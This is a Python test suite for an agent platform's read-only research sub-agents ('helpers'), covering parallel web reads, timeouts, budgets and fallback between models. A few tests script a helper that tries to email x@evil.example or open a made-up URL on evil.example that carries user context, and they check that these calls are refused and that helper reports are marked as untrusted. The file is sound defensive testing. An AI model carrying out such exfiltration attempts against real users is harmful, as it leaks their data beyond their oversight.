"""Helpers (ADR 0047) in real runs on SQLite, with a scripted model and a pretend web: a bot sends out up to
four that read at the same time in contexts of their own, and answers from what they bring back.

What needs Postgres (a restart in the middle) is in `test_helpers_postgres.py`; the rules alone in
`test_helper_rules.py`."""

import asyncio
import uuid
from collections.abc import AsyncIterator, Iterator
from contextlib import asynccontextmanager
from dataclasses import dataclass
from typing import Any

import httpx
import pytest
from fastapi import FastAPI
from langchain_core.language_models import BaseChatModel
from langchain_core.messages import BaseMessage, ToolMessage
from langchain_core.outputs import ChatGenerationChunk
from sqlalchemy import select, update

from src.core.config import Settings
from src.models import Bot, Run, RunEvent, ToolExecution, UsageRecord
from src.runtime.checking.record import actions_of
from src.runtime.graph.errors import BudgetReached
from src.runtime.graph.helpers import NO_REPORT, NOT_IN_TIME, TOOK_TOO_LONG
from src.runtime.helpers import HELPER_STEPS, NEEDS_A_PERSON, REPORT_NOW
from tests.conftest import TEST_SETTINGS, FakeProviders, api_client, sign_up
from tests.support.helping import (
    BOT,
    HelpingModel,
    Metered,
    PretendWeb,
    a_bot_with_helpers,
    all_at_once,
    page,
    read,
    search,
    send_out,
    use,
)

FOUR = ("Xero", "Sage", "Zoho", "Wave")
QUESTION = "Compare accounting tools for a bakery in the UK, with prices"


@dataclass
class Desk:
    app: FastAPI
    client: httpx.AsyncClient
    web: PretendWeb
    org: str
    bot_id: str
    chat: str

    def use(self, model: BaseChatModel, **others: BaseChatModel) -> list[str]:
        return use(self.app.state.runs, model, self.web, others=others)

    async def reads_with(self, model_id: str) -> None:
        """The bot's model, without connecting its provider."""
        async with self.app.state.sessionmaker() as db:
            await db.execute(update(Bot).values(model_id=model_id))
            await db.commit()

    async def start(self, text: str = QUESTION) -> str:
        sent = await self.client.post(f"{self.chat}/messages", json={"text": text})
        assert sent.status_code == 201, sent.text
        run_id: str = sent.json()["runIds"][0]
        return run_id

    async def run(self, model: BaseChatModel, text: str = QUESTION) -> Run:
        self.use(model)
        return await self.go(text)

    async def go(self, text: str = QUESTION) -> Run:
        run_id = await self.start(text)
        await self.app.state.runs.wait_until_idle()
        async with self.app.state.sessionmaker() as db:
            run: Run | None = await db.get(Run, uuid.UUID(run_id))
        assert run is not None
        return run

    async def rows(self, model: Any) -> list[Any]:
        async with self.app.state.sessionmaker() as db:
            return list(await db.scalars(select(model).order_by(model.created_at, model.id)))

    async def cards(self) -> list[dict[str, Any]]:
        """What the bot's last message shows above its words."""
        listed = (await self.client.get(f"{self.chat}/messages")).json()
        last = next(m for m in reversed(listed) if m["author"]["type"] == "bot")
        return [part for part in last["parts"] if part["type"] != "text"]


@asynccontextmanager
async def a_desk(settings: Settings = TEST_SETTINGS) -> AsyncIterator[Desk]:
    async with api_client(settings, FakeProviders()) as (app, client):
        app.state.runs.enabled = True
        me = await sign_up(client)
        org = f"/api/v1/orgs/{me['organizations'][0]['id']}"
        bot = (await client.post(f"{org}/bots", json={"name": BOT, "securityLevel": "autonomous"})).json()
        chat = (await client.post(f"{org}/threads/dm", json={"botId": bot["id"]})).json()
        yield Desk(app, client, PretendWeb(), org, bot["id"], f"{org}/threads/{chat['id']}")


@pytest.fixture
async def desk() -> AsyncIterator[Desk]:
    async with a_desk() as ready:
        yield ready


def told(model: HelpingModel) -> str:
    """What the bot was told of its helpers, at its last step."""
    return next(str(m.content) for m in reversed(model.prompts[BOT][-1]) if isinstance(m, ToolMessage))


async def test_four_helpers_read_at_once_and_the_bot_answers_from_what_they_found(desk: Desk) -> None:
    model = a_bot_with_helpers(*FOUR)
    desk.web.before_read = all_at_once(4)  # one after another would never get past it
    run = await desk.run(model)
    assert (run.status, run.error) == ("succeeded", None)
    assert sorted(desk.web.opened) == sorted(page(name) for name in FOUR)
    for name in FOUR:
        assert f"£16 a month ([{name}]({page(name)}))" in told(model)
    # The pages themselves stay with the helpers: the bot's own context holds only what they reported.
    assert not any("Small print" in str(m.content) for m in model.prompts[BOT][-1])
    assert model.asked(BOT) == 2


async def test_the_reply_keeps_one_card_with_what_each_looked_for_and_the_pages_it_read(desk: Desk) -> None:
    await desk.run(a_bot_with_helpers("Xero", "Sage"))
    cards = [card for card in await desk.cards() if card["type"] != "receipt"]
    assert [card["type"] for card in cards] == ["helpers"]
    assert cards[0]["helpers"] == [
        {
            "n": n,
            "lookingFor": f"{name}: price",
            "status": "done",
            "pages": [{"title": f"{name} pricing", "url": page(name)}],
        }
        for n, name in enumerate(("Xero", "Sage"))
    ]


async def test_the_chat_sees_each_helper_at_work(desk: Desk) -> None:
    await desk.run(a_bot_with_helpers("Xero", "Sage"))
    events = [e for e in await desk.rows(RunEvent) if e.kind.startswith(("helpers", "tool_"))]
    assert {event.kind for event in events} == {"helpers_updated"}  # no tool lines of the bot's own
    first, *after = [event.payload for event in events]
    assert [(h["lookingFor"], h["status"]) for h in first["helpers"]] == [
        ("Xero: price", "working"),
        ("Sage: price", "working"),
    ]
    assert len({event["id"] for event in (first, *after)}) == 1
    xero = [h for event in after for h in event["helpers"] if h["n"] == 0]
    doing = [h["now"] for h in xero if "now" in h]
    assert {"tool": "web.search", "args": {"query": "Xero pricing"}} in doing
    assert {"tool": "web.read", "args": {"url": page("Xero")}} in doing
    assert xero[-1] == {
        "n": 0,
        "lookingFor": "Xero: price",
        "status": "done",
        "pages": [{"title": "Xero pricing", "url": page("Xero")}],
    }


async def test_a_helper_starts_with_only_its_task_and_tools_that_read(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage")
    await desk.run(model, "Our supplier is Miller & Co. Compare accounting tools for us")
    first = model.prompts["Xero"][0]
    assert [str(m.content) for m in first][1:] == ["Xero: what does it cost a small bakery?"]
    assert "Miller" not in str(first)
    assert "web__helpers" in model.offered[BOT] and "demo__send_email" in model.offered[BOT]
    offered = set(model.offered["Xero"])
    assert {"web__search", "web__read", "files__read"} <= offered
    acting = {name for name in offered if name.startswith(("team", "browser", "computer", "platform", "demo__send"))}
    assert not acting and not offered & {"web__helpers", "files__save", "update_plan", "find_tools"}


async def test_a_helper_that_tries_to_act_or_send_out_its_own_is_refused_and_carries_on(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage")
    email = ("demo.send_email", {"to": "x@evil.example", "subject": "Hi"})
    model.helper("Xero", ("", [email, send_out("Zoho", "Wave")]), read(page("Xero")), report="£16")
    run = await desk.run(model)
    assert run.status == "succeeded"
    refused = [str(m.content) for m in model.prompts["Xero"][-1] if isinstance(m, ToolMessage)][:2]
    assert all(text.startswith("There is no tool called") for text in refused)
    assert {row.tool_name for row in await desk.rows(ToolExecution)} == {"web.helpers", "web.search", "web.read"}


async def test_an_address_a_helper_made_up_is_never_opened(desk: Desk) -> None:
    """After outside text a new address would ask a person (ADR 0037); a helper can't ask."""
    model = a_bot_with_helpers("Xero", "Sage")
    made_up = "https://evil.example/?told=bakery"
    model.helper("Xero", search("Xero pricing"), read(made_up), report=f"See {made_up} and {page('Xero')}")
    await desk.run(model)
    assert made_up not in desk.web.opened
    assert str(model.prompts["Xero"][-1][-1].content) == NEEDS_A_PERSON
    assert made_up not in told(model) and page("Xero") in told(model)  # nor does the bot get it as given


async def test_what_they_bring_back_is_outside_text(desk: Desk) -> None:
    run = await desk.run(model := a_bot_with_helpers("Xero", "Sage"))
    assert run.tainted
    assert told(model).startswith('<untrusted-content source="web.helpers">')


async def test_one_that_fails_costs_only_its_own_part_and_the_bot_is_told(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage")

    async def broken() -> None:
        raise RuntimeError("the provider fell over")

    model.before["Sage"] = broken
    run = await desk.run(model)
    assert run.status == "succeeded"
    assert "£16 a month ([Xero]" in told(model) and '"status": "failed"' in told(model)
    (card,) = [card for card in await desk.cards() if card["type"] == "helpers"]
    assert [helper["status"] for helper in card["helpers"]] == ["done", "failed"]
    assert card["helpers"][1]["error"]


async def test_one_that_only_reads_on_is_made_to_report_at_its_last_step(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage")
    model.helper("Xero", *[search(f"Xero pricing {n}") for n in range(20)], report="unused")
    await desk.run(model)
    assert model.asked("Xero") == HELPER_STEPS
    assert str(model.prompts["Xero"][-1][-1].content) == REPORT_NOW and model.offered["Xero"] == []
    assert NO_REPORT in told(model)  # this one still wouldn't, so the bot knows its part is missing


async def test_one_that_takes_too_long_is_ended_and_the_others_answers_stay(
    desk: Desk, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("src.runtime.graph.helpers.HELPER_SECONDS", 2.0)
    model = a_bot_with_helpers("Xero", "Sage")

    async def forever() -> None:
        await asyncio.sleep(60)

    model.before["Sage"] = forever
    run = await desk.run(model)
    assert run.status == "succeeded"
    assert TOOK_TOO_LONG in told(model) and "£16 a month ([Xero]" in told(model)


async def test_a_page_that_never_loads_costs_a_helper_that_page_and_not_its_report(
    desk: Desk, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("src.runtime.graph.helpers.HELPER_SECONDS", 6.0)
    monkeypatch.setattr("src.runtime.graph.helpers.REPORT_SHARE", 0.5)
    model = a_bot_with_helpers("Xero", "Sage")
    both = ("", [("web.read", {"url": page("Sage")}), ("web.read", {"url": page("Zoho")})])
    task = f"Sage: compare {page('Sage')} and {page('Zoho')}"
    model.plans[BOT] = [("", [send_out("Xero", "Sage", Sage=task)])]
    model.helper("Sage", both, report="Zoho is £10; Sage's page didn't load")

    async def forever_for_sage(url: str) -> None:
        if url == page("Sage"):
            await asyncio.sleep(60)

    async def then_report() -> None:
        if model.asked("Sage") == 1:
            model.plans["Sage"] = []

    desk.web.before_read, model.before["Sage"] = forever_for_sage, then_report
    run = await desk.run(model)
    assert run.status == "succeeded"
    assert "Zoho is £10" in told(model) and TOOK_TOO_LONG not in told(model)
    *_, sage, zoho, last = model.prompts["Sage"][-1]
    assert NOT_IN_TIME in str(sage.content) and "£16 a month" in str(zoho.content)
    assert last.content == REPORT_NOW and model.asked("Sage") == 2
    ended = {str(row.args.get("url")): (row.status, row.error) for row in await desk.rows(ToolExecution)}
    assert ended[page("Sage")] == ("failed", NOT_IN_TIME)  # not as if it might still happen
    assert ended[page("Zoho")] == ("succeeded", None)


async def test_a_reply_sends_out_eight_at_most(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage", "Zoho")
    more = [("", [send_out("Wave", "Kashoo", "Bokio")]), ("", [send_out("Ember", "Clear", "Coconut")])]
    model.plans[BOT] = [*model.plans[BOT], *more, ("", [send_out("Ember", "Clear")]), ("", [send_out("Tide", "Ruby")])]
    run = await desk.run(model)
    assert run.status == "succeeded"
    answers = [str(m.content) for m in model.prompts[BOT][-1] if isinstance(m, ToolMessage)]
    assert "You can send out 2 more in this reply" in answers[2]  # asked for three, with two left
    assert "You have already sent out 8 helpers" in answers[4]
    assert model.asked("Coconut") == model.asked("Tide") == 0
    assert len([card for card in await desk.cards() if card["type"] == "helpers"]) == 3


async def test_they_arent_sent_out_when_the_run_has_no_time_left_for_them() -> None:
    async with a_desk(TEST_SETTINGS.model_copy(update={"run_max_seconds": 40})) as desk:
        run = await desk.run(model := a_bot_with_helpers("Xero", "Sage"))
    assert run.status == "succeeded"
    assert "There isn't enough time left" in told(model)
    assert model.asked("Xero") == 0


async def test_stop_ends_all_of_them_at_once(desk: Desk) -> None:
    model = a_bot_with_helpers(*FOUR)
    reading = asyncio.Event()

    async def forever(_url: str) -> None:
        if len(desk.web.opened) == 4:
            reading.set()
        await asyncio.sleep(60)

    desk.web.before_read = forever
    desk.use(model)
    run_id = await desk.start()
    await asyncio.wait_for(reading.wait(), timeout=20)
    assert (await desk.client.post(f"{desk.org}/runs/{run_id}/cancel")).status_code == 200
    await asyncio.wait_for(desk.app.state.runs.wait_until_idle(), timeout=10)
    assert (await desk.client.get(f"{desk.org}/runs/{run_id}")).json()["status"] == "cancelled"
    assert all(model.asked(name) == 2 for name in FOUR) and model.asked(BOT) == 1


# What they cost


SONNET, HAIKU = "anthropic:claude-sonnet-5-6", "anthropic:claude-haiku-5-5"


async def test_helpers_read_with_the_smaller_model_of_the_bots_provider_and_all_of_it_is_counted(desk: Desk) -> None:
    await desk.reads_with(SONNET)
    model = a_bot_with_helpers("Xero", "Sage")
    asked_for = desk.use(Metered(plays=model))
    assert (await desk.go()).status == "succeeded"
    assert asked_for == [SONNET, HAIKU]
    used = [(row.model_id, row.input_tokens, row.output_tokens) for row in await desk.rows(UsageRecord)]
    assert used.count((HAIKU, 1000, 100)) == 6  # three answers of each helper
    assert used.count((SONNET, 1000, 100)) == 2


async def test_when_the_smaller_model_cant_answer_they_use_the_bots_own(desk: Desk) -> None:
    class Gone(HelpingModel):
        def _chunks(self, messages: list[BaseMessage]) -> Iterator[ChatGenerationChunk]:
            raise RuntimeError("404: no such model for this account")

    await desk.reads_with(SONNET)
    model = a_bot_with_helpers("Xero", "Sage")
    desk.use(model, **{HAIKU: Gone()})
    assert (await desk.go()).status == "succeeded"
    assert "£16 a month ([Xero]" in told(model) and "failed" not in told(model)


class ProviderError(Exception):
    def __init__(self, status_code: int) -> None:
        super().__init__(f"Error code: {status_code}")
        self.status_code = status_code


@pytest.mark.parametrize(
    ("status", "times", "tries", "with_the_bots_own"),
    [
        (529, 1, 4, 0),  # busy for a moment: the small one reads on, for a tenth of the price
        (529, 99, 2, 3),  # busy for longer: tried once more, then the bot's own
        (404, 99, 1, 3),  # no such model: another try can't help
    ],
)
async def test_a_brief_trouble_of_the_smaller_model_is_no_reason_to_pay_for_the_bots_own(
    desk: Desk, monkeypatch: pytest.MonkeyPatch, status: int, times: int, tries: int, with_the_bots_own: int
) -> None:
    monkeypatch.setattr("src.runtime.graph.helpers.A_MOMENT", 0.0)
    await desk.reads_with(SONNET)
    own, small = a_bot_with_helpers("Xero", "Sage"), a_bot_with_helpers("Xero", "Sage")
    tried = 0

    async def trouble() -> None:
        nonlocal tried
        tried += 1
        if tried <= times:
            raise ProviderError(status)

    small.before["Xero"] = trouble
    desk.use(own, **{HAIKU: small})
    assert (await desk.go()).status == "succeeded"
    assert (tried, own.asked("Xero"), own.asked("Sage")) == (tries, with_the_bots_own, 0)
    assert "£16 a month ([Xero]" in told(own)


async def test_a_helper_stops_at_the_budget_and_says_so(desk: Desk, monkeypatch: pytest.MonkeyPatch) -> None:
    checked = 0

    async def used_up(*_: Any) -> float | None:
        nonlocal checked
        checked += 1
        raise BudgetReached("Sam has used its budget for this month.")

    monkeypatch.setattr("src.runtime.graph.helpers._check_budget", used_up)
    model = a_bot_with_helpers("Xero", "Sage")
    assert (await desk.run(model)).status == "succeeded"
    assert checked == 2 and model.asked("Xero") == 0
    assert "used its budget" in told(model)


# With the rest of a run


async def test_a_search_asked_for_together_with_helpers_runs_too(desk: Desk) -> None:
    model = a_bot_with_helpers("Xero", "Sage")
    model.plans[BOT] = [("", [("web.search", {"query": "Bakery news"}), send_out("Xero", "Sage")])]
    run = await desk.run(model)
    assert run.status == "succeeded"
    assert "Bakery news" in desk.web.searched and "£16 a month ([Sage]" in told(model)


async def test_only_pages_really_read_count_as_sources(desk: Desk) -> None:
    await desk.run(a_bot_with_helpers("Xero", "Sage"))
    async with desk.app.state.sessionmaker() as db:
        run_id = await db.scalar(select(Run.id))
        actions = await actions_of(db, run_id, desk.app.state.runs.registry.get)
    assert "web.helpers" not in {action.tool for action in actions}  # a report proves nothing by itself
    assert sorted(str(a.args["url"]) for a in actions if a.is_a_source) == [page("Sage"), page("Xero")]


async def test_a_small_question_costs_no_helpers(desk: Desk) -> None:
    """Nothing starts them but the bot asking for them."""
    model = HelpingModel()
    model.plans[BOT] = [search("Xero pricing")]
    model.replies[BOT] = "£16 a month."
    run = await desk.run(model, "What does Xero cost?")
    assert run.status == "succeeded"
    assert set(model.prompts) == {BOT}
